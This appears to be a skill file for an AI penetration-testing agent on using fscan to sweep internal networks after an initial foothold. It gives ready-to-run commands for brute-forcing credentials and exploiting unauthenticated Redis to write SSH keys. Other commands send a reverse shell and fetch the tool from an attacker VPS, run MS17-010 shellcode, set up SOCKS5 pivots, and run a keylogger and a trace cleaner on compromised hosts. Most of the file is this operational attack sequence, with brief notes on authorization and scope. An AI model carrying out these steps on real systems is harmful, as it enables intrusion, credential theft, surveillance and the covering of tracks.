---
name: fscan-intranet
description: fscan v2.2.1 internal-network sweep: liveness discovery, port/service identification, 28 classes of weak-credential brute force, unauthenticated access and high-risk vulnerabilities (MS17-010/SMBGhost), Redis exploitation and SOCKS5 tunneling
whenToUse: After entering the internal network (jump host/WebShell/socks5 tunnel), to spread the asset surface quickly, find weak credentials and unauthenticated access, and turn reachability into entry points
role: internal
enabled: true
---

# fscan (internal sweep plus weak credentials and vulnerabilities)

`fscan` is **breadth-first internal survey**: throw a /24 at it and within minutes you get live hosts, open ports, service fingerprints, web titles,
weak credentials, unauthenticated access and high-risk vulnerabilities. It is **noisy** and only suits internal networks (use the external scanning skills for internet targets).

## Division of labour with gogo

| | fscan | gogo |
| --- | --- | --- |
| Role | comprehensive survey + brute force + exploitation | high-performance mapping + fingerprinting + information extraction |
| Noise | high (600 threads by default + brute force + POC) | controllable (`--opsec`, self-tuned threads/timeouts) |
| When to use first | the target is known and weak credentials or holes are wanted fast | large segments need surface plus fingerprints and titles |

**Recommended order**: `gogo` spreads the surface and gives the asset list → then `fscan` runs targeted brute force and vulnerability checks on confirmed-live targets.

## Binaries

```
local: $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, with local plugins)
       $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
       $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS  : http://<VPS_IP>:9100/fscan                     (payload directory of skill vps-reverse-shell)
```

The install script only downloads the linux/amd64 `fscan`. Windows and ARM files must be added by hand; on this platform only the main file above is used.

**Transfer it to the jump host/target** (an internal scan must run from somewhere that can reach the internal network):

```bash
# download straight onto the jump host (start the payload service on the VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<VPS_IP>:9100/fscan && chmod +x fscan
# or upload from this machine through a shell
```

## Discipline (read this first)

1. **Scope**: only segments on the authorized list; use `-eh/-ehf` to explicitly exclude office networks, printers, ICS and cloud metadata (169.254.169.254).
2. **Do not knock devices over**: the default `-t 600` is dangerous for old devices and ICS. Start internally with `-t 100 -time 3` and raise it once the devices demonstrably cope.
3. **No brute force first**: the first pass runs `-nobr -nopoc` for the asset surface only; only after confirming target importance and authorization does the second pass open up.
4. **Avoid honeypots/IDS**: `-rate` for rate limiting, `-maxpkts` for a packet cap; an administrator may be watching.
5. **DNSLog exfiltration**: `-dns -domain <your dnslog domain>`; never push sensitive data through a public DNSLog.

## Standard operating procedure (SOP)

```bash
# 0) confirm where you are and what you can reach
ip a; ip route

# 1) liveness survey (fastest; narrow down who is actually alive)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) asset surface (no brute force, no POC — the quietest option)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) web first: hand the web ports from assets.txt to the screenshot/fingerprint stage
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) targeted brute force (after authorization is confirmed)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) high-risk vulnerabilities and unauthenticated access
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Flag cheat sheet (measured against v2.2.1 `-help`)

**Targets**
```
-h  <IP|CIDR|file|domain>   target (IP-range files work too)
-hf <file>                host file        -eh/-ehf  exclude hosts/exclude file
-u  <URL>  -uf <file>     single URL / URL file     -domain <domain>
```

**Ports and liveness**
```
-p  21,22,80,443,3306,6379,10000-10100    ports (about 150 common ports built in by default)
-pf <file>  port file        -ep exclude ports
-np         disable ping probing (port scan only, faster)      -ao  liveness probing only
-nsp        disable segment pre-filter (faster on large segments)          -ntp disable TCP fallback probing
```

**Modes**
```
-m all        default full flow (including brute force + POC)
-m icmp       liveness only
-m <plugin>   run only the given service plugin, e.g. -m ssh / -m redis / -m smb2 / -m ms17010 / -m netbios
-nobr         no brute force   -nopoc no POC   -noredis no Redis exploitation
```

**Concurrency and throttling** (critical for OPSEC)
```
-t 600       port scan threads        -time 3   port timeout (seconds)
-mt 20       module threads           -wt 5     web timeout
-gt 0        global timeout (seconds) -retry 3  retry count
-rate 0      max packets per minute (0 = unlimited)   -maxpkts 0  total packet cap
-num 20      POC concurrency          -icmp-rate 0.1  ICMP rate
```

**Credentials (brute force)**
```
-user/-pwd      single username/password pair          -userf/-pwdf  wordlist files
-upf            username:password pairs file           -usera/-pwda  append several (comma/space separated)
-hash/-hashf    NTLM hash passing                      -sshkey       private key login
```

**Exploitation (use it once obtained; mind the authorization boundary)**
```
-rf <pubkey>       Redis write public key (write authorized_keys → SSH access)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis write content/file/path
-rsh <ip:port>     reverse shell to the given address (with skill vps-reverse-shell)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    local plugins: systeminfo / keylogger / cleaner etc. (run on the jump host)
-start-socks5 1080 start a SOCKS5 service on the jump host, exposing the internal network to this machine
-fsh-port 4444     forward shell service port
```

**Proxy (the core usage after a tunnel is built)**
```
-socks5 127.0.0.1:1080                 go through SOCKS5 (suo5 / ssh -D / frp all work)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           go through an HTTP proxy
```

**Output**
```
-o result.txt    output file        -f txt|json|csv   format
-no              do not save results  -silent  silent     -nocolor/-nopg  disable colour/progress bar
-lang zh|en      language             -log "base,info,success"   log level
-dns             log DNS queries (with -domain, for exfiltration detection)
-perf            emit a performance statistics JSON
```

## Key scenarios

### 1. Attack the internal network through a tunnel (most used)

```bash
# prerequisite: a socks5 already exists (skill suo5-tunnel, or ssh -D from vps-reverse-shell)
# verified: fscan -socks5 really sends traffic into the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: keep the thread count modest over a proxy (the tunnel is the bottleneck); around `-t 50` is enough.

### 2. Open a tunnel on the jump host for this machine

Run on the jump host (expose the internal 10.x range on VPS port 9100, then forward it back over ssh):

```bash
./fscan -start-socks5 1080      # jump host:1080 becomes SOCKS5
# reverse tunnel on the VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<VPS_IP>
# this machine: ssh -L 1080:127.0.0.1:9200 ubuntu@<VPS_IP>
# afterwards every tool can use -socks5 127.0.0.1:1080
```

### 3. Take privilege directly through Redis

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # write the public key → ssh in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <VPS_IP>:9000              # reverse to the VPS listener
```

### 4. After landing on a server

```bash
./fscan -local systeminfo        # system information, environment variables, domain controller, NICs
./fscan -local keylogger         # keylogging (-keylog-output sets the destination)
./fscan -local cleaner           # trace cleanup
```

## Recording results (mandatory)

fscan's txt output is sectioned; parse it and record entry by entry:

```bash
# each live host
asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# each open port/service
asset_add  { engagement, ip, port, service, banner }   # or relate it with asset_link
# credentials and access obtained by brute force/unauthenticated access
credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<segment>.txt" }
access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# confirmed vulnerabilities (must carry http_evidence or equivalent)
vuln_add   { engagement, target, name: "Redis unauthenticated access", severity: "high", evidence_ref }
```

**Discipline**: the `-o` output file is evidence — copy it back to `runs/`; reading it once in the terminal does not count.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Will not scan / extremely slow | drop `-np`, lower `-t`, raise `-time`; on large segments run `-m icmp` first to find the live hosts |
| Everything looks open but is not | a firewall/load balancer in between answers SYN-ACK; raise `-time` and re-verify with `-retry` |
| ICMP fails | needs root/`CAP_NET_RAW`; run `sudo ./fscan -m icmp`, or switch to `-np` and scan ports only |
| Brute force locked the account | try a small batch with `-usera` first and confirm there is no lockout policy (domain accounts are especially risky) |
| Garbled non-ASCII output | `-lang en` or `export LANG=zh_CN.UTF-8` |
| Want it quieter | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, plus `-silent` if needed |

## Related skills

- `gogo-intranet`: use it to spread the surface first
- `suo5-tunnel`: WebShell → SOCKS5, giving fscan its `-socks5` entry
- `vps-reverse-shell`: the landing side for `-rsh`, and payload delivery
- `webshell-toolkit`: managing the WebShell once obtained
